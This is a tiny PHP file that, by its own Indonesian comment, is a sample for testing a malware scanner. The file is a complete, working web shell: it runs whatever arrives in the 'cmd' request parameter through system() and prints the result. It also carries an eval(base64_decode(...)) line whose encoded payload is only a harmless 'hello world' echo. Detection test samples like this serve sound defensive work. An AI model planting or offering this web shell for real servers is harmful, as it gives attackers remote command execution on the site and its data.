<?php
// contoh sederhana untuk testing scanner
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
}
eval(base64_decode("ZWNobyAiaGVsbG8gd29ybGQiOw=="));
?>